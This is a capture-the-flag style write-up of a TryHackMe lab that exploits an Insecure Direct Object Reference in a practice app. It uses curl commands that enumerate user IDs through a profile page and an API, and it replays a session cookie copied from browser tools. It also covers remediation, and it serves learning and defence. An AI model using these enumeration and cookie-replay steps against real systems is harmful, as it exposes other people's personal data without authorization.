# 🔓 Task 3 - Insecure Direct Object Reference (IDOR)

<p align="center">

<img src="https://img.shields.io/badge/TryHackMe-Guided%20Pentest%3A%20Web-red?style=for-the-badge">

<img src="https://img.shields.io/badge/Phase-IDOR-blue?style=for-the-badge">

<img src="https://img.shields.io/badge/Status-Completed-brightgreen?style=for-the-badge">

</p>

---

# 📖 Executive Summary

After successfully authenticating as a normal user during the reconnaissance phase, the next objective was to assess whether the application correctly enforced authorization controls.

The application referenced user profiles using a numeric `id` parameter.

Testing demonstrated that changing the `id` value allowed access to profiles belonging to other users without any authorization checks.

The same issue was also present within the application's REST API.

This is a classic example of an **Insecure Direct Object Reference (IDOR)** vulnerability.

---

# 🎯 Objective

Verify whether authenticated users are restricted to accessing only their own resources.

---

# 🧪 Lab Information

| Item | Value |
|------|-------|
| Platform | TryHackMe |
| Room | Guided Pentest: Web |
| Module | Penetration Testing Foundations |
| Phase | Task 3 – IDOR |

---

# 🖥 Environment

| Component | Value |
|------------|---------|
| OS | Kali Linux |
| Browser | Firefox |
| VPN | TryHackMe OpenVPN |
| Target | RecruitX |

---

# 📚 What is IDOR?

**Insecure Direct Object Reference (IDOR)** occurs when an application exposes a direct reference to an internal object (such as a user ID) without verifying whether the current user is authorized to access that object.

Example:

```
profile.php?id=6
```

Changing it to

```
profile.php?id=1
```

should not reveal another user's information.

However, RecruitX returned another user's profile.

---

# 🔎 Initial Observation

Logged in as:

| Property | Value |
|----------|-------|
| Username | Test |
| Role | Candidate |
| Profile URL | `/profile.php?id=6` |

The application uses the numeric parameter:

```
id=
```

as the user identifier.

---

# 🧪 Testing the Vulnerability

## Original Request

```
http://10.81.160.89/profile.php?id=6
```

Returned:

- Test
- Candidate

---

## Modified Request

Changed

```
id=6
```

to

```
id=1
```

```
http://10.81.160.89/profile.php?id=1
```

The application returned:

| Field | Value |
|--------|-------|
| Name | Sarah Mitchell |
| Email | s.mitchell@recruitx.thm |
| Role | administrator |

No authorization check was performed.

---

# 🍪 Extracting Session Cookie

The current authenticated session was extracted from Firefox Developer Tools.

Location:

```
Developer Tools
    ↓
Storage
    ↓
Cookies
    ↓
PHPSESSID
```

Example:

```
PHPSESSID=63en6jcrt8tn5ifcvjgb99q1ic
```

---

# 💻 Verifying via curl

The same request was reproduced from the terminal.

Command:

```bash
curl -s \
-b "PHPSESSID=63en6jcrt8tn5ifcvjgb99q1ic" \
"http://10.81.160.89/profile.php?id=1" \
| grep "fw-semibold"
```

Output

```
Sarah Mitchell
s.mitchell@recruitx.thm
March 24, 2026
```

The response confirmed that the vulnerability exists outside the browser as well.

---

# 🔌 API Testing

Previously discovered endpoint:

```
/api/user
```

was tested.

---

## User ID 1

Request

```bash
curl -s "http://10.81.160.89/api/user?id=1"
```

Response

```json
{
"id":1,
"name":"Sarah Mitchell",
"email":"s.mitchell@recruitx.thm",
"role":"administrator",
"created":"2026-03-24"
}
```

---

## User ID 2

```bash
curl -s "http://10.81.160.89/api/user?id=2"
```

Response

```json
{
"id":2,
"name":"James Crawford",
"email":"j.crawford@recruitx.thm",
"role":"hiring_manager",
"created":"2026-03-24"
}
```

---

## User ID 3

```bash
curl -s "http://10.81.160.89/api/user?id=3"
```

Response

```json
{
"id":3,
"name":"Priya Desai",
"email":"p.desai@recruitx.thm",
"role":"hiring_manager",
"created":"2026-03-24"
}
```

---

## User ID 6

```bash
curl -s "http://10.81.160.89/api/user?id=6"
```

Response

```json
{
"id":6,
"name":"Test",
"email":"testuser@fake.thm",
"role":"candidate",
"created":"2026-03-27"
}
```

---

# 🚨 Vulnerability Analysis

The application trusted the user supplied identifier.

Instead of verifying ownership,

```
User Session
      ↓
Profile ID
```

the application simply returned

```
SELECT * FROM users WHERE id=<parameter>
```

As a result, any authenticated user could enumerate every account by incrementing the numeric identifier.

---

# 🎯 Security Impact

An attacker could:

- Enumerate all users
- Obtain user names
- Discover email addresses
- Identify administrator accounts
- Identify hiring managers
- Collect sensitive profile information
- Use gathered information for phishing or privilege escalation attacks

---

# 🛡 Recommended Remediation

Instead of trusting the supplied ID,

the application should verify ownership.

Example:

```php
if($_SESSION['user_id'] != $_GET['id']){
    http_response_code(403);
    exit();
}
```

Alternatively,

retrieve the profile directly from the authenticated session.

Example:

```php
$user = $_SESSION['user_id'];
```

instead of

```php
$id = $_GET['id'];
```

---

# 📷 Evidence

```
22-profile-original.png

23-profile-id-1.png

24-devtools-storage-cookie.png

25-curl-profile-idor.png

26-api-user-1.png

27-api-user-2.png

28-terminal-api-enumeration.png
```

---

# 📚 Lessons Learned

This exercise demonstrated:

- Identifying predictable object identifiers
- Testing authorization controls
- Exploiting IDOR through browser requests
- Reproducing requests using curl
- Extracting authenticated session cookies
- Enumerating REST API endpoints
- Understanding Broken Access Control

---

# 🛠 Tools Used

| Tool | Purpose |
|------|----------|
| Firefox | Manual Testing |
| Firefox Developer Tools | Cookie Extraction |
| curl | HTTP Request Testing |
| TryHackMe | Vulnerable Lab |
| Kali Linux | Attacker Environment |

---

# 📖 References

- OWASP Top 10 2021 – Broken Access Control
- OWASP Web Security Testing Guide
- CWE-639: Authorization Bypass Through User-Controlled Key
- TryHackMe – Guided Pentest: Web
